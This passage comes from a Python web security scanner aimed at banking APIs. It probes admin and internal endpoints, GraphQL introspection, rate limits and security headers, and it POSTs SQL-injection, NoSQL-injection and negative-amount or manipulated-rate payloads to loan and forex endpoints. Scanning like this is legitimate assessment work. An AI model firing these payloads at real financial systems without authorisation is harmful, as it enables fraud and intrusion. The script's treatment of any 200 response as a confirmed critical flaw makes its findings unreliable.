    "/swagger", "/api/swagger", "/api/docs",
    "/openapi", "/api/openapi",
    "/api/status", "/api/health", "/api/version",
    "/api/metrics", "/api/info",
    "/api/admin", "/admin", "/api/debug",
    "/api/internal", "/internal",
    "/api/proxy", "/api/forward",
    "/api/redirect", "/api/rewrite",
]

def scan_api_gateway(target: str, timeout: int = 10):
    base = target.rstrip("/")
    for path in API_GATEWAY_PATHS:
        url = base + path
        status, body, headers = make_request(url, timeout=timeout)
        if status != 200:
            continue
        add_vuln("api_gateway", url, "api_gateway_exposed",
                 f"API gateway/admin endpoint accessible: {path}", "high")
        if "graphql" in path.lower() and body:
            if '"data"' in body or '"errors"' in body:
                # Test GraphQL introspection
                gql_query = '{"query":"{__schema{types{name}}}"}'
                s, b, _ = make_request(url, method="POST", body=gql_query,
                                       headers={"Content-Type": "application/json"},
                                       timeout=timeout)
                if s == 200 and "__schema" in (b or ""):
                    add_vuln("api_gateway", url, "graphql_introspection",
                             "GraphQL introspection enabled - schema disclosure", "critical")
        if "swagger" in path.lower() or "openapi" in path.lower() or "docs" in path.lower():
            if body and ("openapi" in body.lower() or "swagger" in body.lower() or "paths" in body.lower()):
                add_vuln("api_gateway", url, "api_docs_exposed",
                         f"API documentation exposed: {path}", "high")

# ====== 13. RATE LIMITING TESTING ======

def scan_rate_limiting(target: str, timeout: int = 5):
    base = target.rstrip("/")
    test_paths = ["/api/login", "/api/auth", "/api/token", "/", "/api/transfer"]
    for path in test_paths[:3]:
        url = base + path
        statuses = []
        for _ in range(30):
            s, _, _ = make_request(url, timeout=timeout)
            statuses.append(s)
            if s is None:
                break
        if statuses:
            success_count = sum(1 for s in statuses if s and s < 500)
            if success_count == len(statuses):
                add_vuln("rate_limiting", url, "no_rate_limiting",
                         f"No rate limiting detected after {len(statuses)} requests ({success_count} success)",
                         "high", "PCI-DSS 6.5 - Rate limiting / OWASP API3")

# ====== 14. ENCRYPTION AUDIT ======

def scan_encryption(target: str):
    status, body, headers = make_request(target, timeout=10)
    if not headers:
        return
    # Check HSTS
    hsts = headers.get("Strict-Transport-Security", "")
    if not hsts:
        add_vuln("encryption_audit", target, "no_hsts",
                 "Missing HSTS header", "medium", "PCI-DSS 4.1")
    elif "max-age=31536000" not in hsts:
        add_vuln("encryption_audit", target, "hsts_short_duration",
                 "HSTS max-age less than 1 year", "medium")
    elif "includeSubDomains" not in hsts:
        add_vuln("encryption_audit", target, "hsts_no_subdomains",
                 "HSTS missing includeSubDomains", "low")
    if "preload" in hsts:
        add_vuln("encryption_audit", target, "hsts_preload_eligible",
                 "HSTS preload eligible", "info")
    # Check CSP
    csp = headers.get("Content-Security-Policy", "")
    if not csp:
        add_vuln("encryption_audit", target, "no_csp",
                 "Missing Content-Security-Policy header", "medium")
    else:
        if "unsafe-inline" in csp:
            add_vuln("encryption_audit", target, "csp_unsafe_inline",
                     "CSP allows unsafe-inline scripts", "high")
        if "unsafe-eval" in csp:
            add_vuln("encryption_audit", target, "csp_unsafe_eval",
                     "CSP allows unsafe-eval", "high")
    # Check security headers
    x_frame = headers.get("X-Frame-Options", "")
    if not x_frame:
        add_vuln("encryption_audit", target, "no_x_frame_options",
                 "Missing X-Frame-Options header", "medium")
    x_xss = headers.get("X-XSS-Protection", "")
    if not x_xss:
        add_vuln("encryption_audit", target, "no_x_xss_protection",
                 "Missing X-XSS-Protection header", "low")
    x_ct = headers.get("X-Content-Type-Options", "")
    if x_ct != "nosniff":
        add_vuln("encryption_audit", target, "no_x_content_type_options",
                 "Missing X-Content-Type-Options: nosniff", "low")
    referrer = headers.get("Referrer-Policy", "")
    if not referrer:
        add_vuln("encryption_audit", target, "no_referrer_policy",
                 "Missing Referrer-Policy header", "low")
    # Check cookies
    set_cookie = headers.get("Set-Cookie", "")
    if set_cookie:
        if "Secure" not in set_cookie:
            add_vuln("encryption_audit", target, "cookie_no_secure",
                     "Cookie missing Secure flag", "high")
        if "HttpOnly" not in set_cookie:
            add_vuln("encryption_audit", target, "cookie_no_httponly",
                     "Cookie missing HttpOnly flag", "medium")
        if "SameSite" not in set_cookie:
            add_vuln("encryption_audit", target, "cookie_no_samesite",
                     "Cookie missing SameSite attribute", "medium")

# ====== 15. LOAN SECURITY ======

LOAN_PATHS = [
    "/api/loan", "/api/credit", "/api/mortgage",
    "/api/lending", "/api/line-of-credit",
    "/api/credit-score", "/api/loan-application",
    "/api/loan-status", "/api/credit-limit",
    "/api/overdraft", "/api/interest-rate",
]

def scan_loan_security(target: str, timeout: int = 10):
    base = target.rstrip("/")
    for path in LOAN_PATHS:
        url = base + path
        loan_tests = [
            ('{"amount":99999999,"income":1,"creditScore":850}',
             "loan_excessive_amount", "Excessive loan relative to income", "critical"),
            ('{"amount":10000,"income":999999,"creditScore":300}',
             "loan_low_credit", "Loan with low credit score accepted", "high"),
            ('{"amount":-5000,"income":50000,"creditScore":700}',
             "loan_negative", "Negative loan amount accepted", "critical"),
            ('{"amount":10000,"income":50000,"creditScore":700,"interestRate":-5}',
             "loan_negative_interest", "Negative interest rate accepted", "critical"),
            ('{"amount":10000,"income":50000,"creditScore":700,"interestRate":0.001}',
             "loan_manipulated_rate", "Manipulated interest rate", "high"),
            ('{"amount":10000,"income":"\' OR \'1\'=\'1","creditScore":700}',
             "loan_sqli", "SQL injection in income field", "critical"),
            ('{"amount":10000,"income":50000,"creditScore":{"$gt":0}}',
             "loan_nosql", "NoSQL injection in credit score", "critical"),
        ]
        for tbody, vtype, detail, sev in loan_tests:
            s, b, _ = make_request(url, method="POST", body=tbody,
                                   headers={"Content-Type": "application/json"},
                                   timeout=timeout)
            if s == 200:
                add_vuln("loan_security", url, vtype, detail, sev)

# ====== 16. FOREX SECURITY ======

FOREX_PATHS = [
    "/api/currency-exchange", "/api/forex",
    "/api/fx", "/api/currency-conversion",
    "/api/exchange-rate",
]

def scan_forex_security(target: str, timeout: int = 10):
    base = target.rstrip("/")
    for path in FOREX_PATHS:
        url = base + path
        forex_tests = [
            ('{"from":"USD","to":"EUR","amount":1000,"rate":-2}',
             "forex_negative_rate", "Negative exchange rate accepted", "critical"),
            ('{"from":"USD","to":"EUR","amount":1000,"rate":0}',
             "forex_zero_rate", "Zero exchange rate (free money)", "critical"),
            ('{"from":"USD","to":"USD","amount":1000,"rate":1.5}',
             "forex_same_currency", "Same currency with manipulated rate", "critical"),
            ('{"from":"USD","to":"EUR","amount":1000,"rate":1000000}',
             "forex_extreme_rate", "Extreme exchange rate", "high"),
            ('{"from":"USD","to":"EUR","amount":0.000000001,"rate":1.0}',
             "forex_micro", "Micro forex transaction (book manipulation)", "medium"),
        ]
        for tbody, vtype, detail, sev in forex_tests:
            s, b, _ = make_request(url, method="POST", body=tbody,
                                   headers={"Content-Type": "application/json"},
                                   timeout=timeout)
            if s == 200:
                add_vuln("forex_security", url, vtype, detail, sev)

# ====== MAIN ======

def run(target: str) -> Dict:
    print(f"[*] Starting Alfannan Banking/Enterprise scan for: {target}", file=sys.stderr)
    timeout = 10

    scan_banking_endpoints(target, timeout)
    print(f"[+] Banking endpoints scan complete: {len(results['banking_endpoints'])} issues", file=sys.stderr)

    scan_pci_compliance(target, timeout)
    print(f"[+] PCI compliance scan complete: {len(results['pci_compliance'])} issues", file=sys.stderr)

    scan_swift_security(target, timeout)
    print(f"[+] SWIFT security scan complete: {len(results['swift_security'])} issues", file=sys.stderr)

    scan_iso20022_security(target, timeout)
    print(f"[+] ISO 20022 scan complete: {len(results['iso20022_security'])} issues", file=sys.stderr)

    scan_open_banking(target, timeout)
    print(f"[+] Open Banking scan complete: {len(results['open_banking'])} issues", file=sys.stderr)

    scan_core_banking(target, timeout)
    print(f"[+] Core banking scan complete: {len(results['core_banking'])} issues", file=sys.stderr)

    scan_transfer_security(target, timeout)
    print(f"[+] Transfer security scan complete: {len(results['transfer_security'])} issues", file=sys.stderr)

    scan_fraud_detection(target, timeout)
    print(f"[+] Fraud detection scan complete: {len(results['fraud_detection'])} issues", file=sys.stderr)

    scan_card_security(target, timeout)
    print(f"[+] Card security scan complete: {len(results['card_security'])} issues", file=sys.stderr)

    scan_enterprise_auth(target, timeout)
    print(f"[+] Enterprise auth scan complete: {len(results['enterprise_auth'])} issues", file=sys.stderr)

    scan_cloud_metadata(target, timeout)
    print(f"[+] Cloud metadata scan complete: {len(results['cloud_metadata'])} issues", file=sys.stderr)

    scan_api_gateway(target, timeout)
    print(f"[+] API gateway scan complete: {len(results['api_gateway'])} issues", file=sys.stderr)

    scan_rate_limiting(target, timeout)
    print(f"[+] Rate limiting scan complete: {len(results['rate_limiting'])} issues", file=sys.stderr)

    scan_encryption(target)
    print(f"[+] Encryption audit complete: {len(results['encryption_audit'])} issues", file=sys.stderr)

    scan_loan_security(target, timeout)
    print(f"[+] Loan security scan complete: {len(results['loan_security'])} issues", file=sys.stderr)

    scan_forex_security(target, timeout)
    print(f"[+] Forex security scan complete: {len(results['forex_security'])} issues", file=sys.stderr)

    print(f"[*] Alfannan Banking/Enterprise scan complete: {sum(len(v) for v in results.values())} total issues", file=sys.stderr)
    return results

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: banking_scanner.py <target_url>", file=sys.stderr)
        sys.exit(1)
    target = sys.argv[1]
    output = run(target)
    print(json.dumps(output, indent=2))
